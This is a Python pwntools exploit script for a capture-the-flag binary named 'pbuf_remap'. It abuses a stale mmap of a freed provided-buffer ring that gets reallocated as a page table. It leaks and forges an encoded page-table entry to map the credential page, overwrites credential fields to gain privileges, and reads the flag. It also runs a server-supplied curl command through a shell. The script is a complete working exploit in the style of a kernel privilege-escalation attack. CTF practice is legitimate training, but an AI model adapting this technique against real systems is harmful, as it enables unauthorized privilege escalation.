#!/usr/bin/env python3
from pwn import *
import re
import sys
import subprocess

context.binary = ELF("./pbuf_remap", checksec=False)
context.log_level = "info"

def solve_pow(io):
    io.recvuntil(b"proof of work:")
    line = io.recvline_contains(b"curl")
    cmd = line.decode().strip()

    log.info(f"PoW command: {cmd}")

    sol = subprocess.check_output(cmd, shell=True).strip()
    log.success(f"PoW solution: {sol.decode(errors='ignore')}")

    io.sendlineafter(b"solution:", sol)

def start():
    if len(sys.argv) >= 4 and sys.argv[1].upper() == "REMOTE":
        io = remote(sys.argv[2], int(sys.argv[3]))
        solve_pow(io)
        return io

    if len(sys.argv) >= 3:
        io = remote(sys.argv[1], int(sys.argv[2]))
        solve_pow(io)
        return io

    return process("./pbuf_remap")

p = start()

def menu(x):
    p.sendlineafter(b"> ", str(x).encode())

def register_pbuf(bgid, entries, flags):
    menu(1)
    p.sendlineafter(b"bgid: ", str(bgid).encode())
    p.sendlineafter(b"entries: ", str(entries).encode())
    p.sendlineafter(b"flags: ", str(flags).encode())

def mmap_pbuf(bgid):
    menu(2)
    p.sendlineafter(b"bgid: ", str(bgid).encode())

def unregister_pbuf(bgid):
    menu(3)
    p.sendlineafter(b"bgid: ", str(bgid).encode())

def pbuf_add(map_id, idx, addr, length, bid, resv):
    menu(4)
    p.sendlineafter(b"map: ", str(map_id).encode())
    p.sendlineafter(b"idx: ", str(idx).encode())
    p.sendlineafter(b"addr: ", str(addr).encode())
    p.sendlineafter(b"len: ", str(length).encode())
    p.sendlineafter(b"bid: ", str(bid).encode())
    p.sendlineafter(b"resv: ", str(resv).encode())

def inspect(map_id, idx):
    menu(5)
    p.sendlineafter(b"map: ", str(map_id).encode())
    p.sendlineafter(b"idx: ", str(idx).encode())

    data = p.recvuntil(b"\n", drop=False)
    while b"addr=" not in data:
        data = p.recvuntil(b"\n", drop=False)

    log.info(data.decode(errors="ignore").strip())

    m = re.search(
        rb"addr=0x([0-9a-fA-F]+).*?len=0x([0-9a-fA-F]+).*?bid=0x([0-9a-fA-F]+).*?resv=0x([0-9a-fA-F]+)",
        data,
    )
    if not m:
        raise RuntimeError(f"parse inspect failed: {data!r}")

    addr = int(m.group(1), 16)
    length = int(m.group(2), 16)
    bid = int(m.group(3), 16)
    resv = int(m.group(4), 16)

    second_qword = length | (bid << 32) | (resv << 48)
    return addr, second_qword

def create_mm():
    menu(6)

def vm_write(vm, va, data):
    menu(9)
    p.sendlineafter(b"vm: ", str(vm).encode())
    p.sendlineafter(b"va: ", str(va).encode())
    p.sendlineafter(b"len: ", str(len(data)).encode())
    p.sendlineafter(b"hex: ", data.hex().encode())

def open_flag():
    menu(10)

# Step 1: pbuf ring 1 page
register_pbuf(bgid=1, entries=256, flags=1)

# Step 2: stale mmap
mmap_pbuf(bgid=1)
unregister_pbuf(bgid=1)

# Step 3: reallocate freed pbuf page as page table
create_mm()

# Step 4: leak encoded PTE[7]
_, enc_pte7 = inspect(map_id=0, idx=3)

cred_pfn = 1
scratch_pfn = 3

key = enc_pte7 ^ ((scratch_pfn << 12) | 7)
enc_cred_pte = key ^ ((cred_pfn << 12) | 7)

log.success(f"enc_pte7     = {enc_pte7:#x}")
log.success(f"pte key      = {key:#x}")
log.success(f"cred pte enc = {enc_cred_pte:#x}")

# Step 5: overwrite PTE[0] to map VA 0x0000 -> cred physical page
pbuf_add(
    map_id=0,
    idx=0,
    addr=enc_cred_pte,
    length=0,
    bid=0,
    resv=0,
)

# Step 6: patch cred fields
patch = b"\x00" * 16 + b"\xff" * 8
vm_write(vm=0, va=0x8, data=patch)

# Step 7: read flag
open_flag()

data = p.recvuntil(b"}", timeout=5)
m = re.search(rb"v1t\{[^}]+\}", data)

if m:
    success(m.group(0).decode())
else:
    print(data.decode(errors="ignore"))
    p.interactive()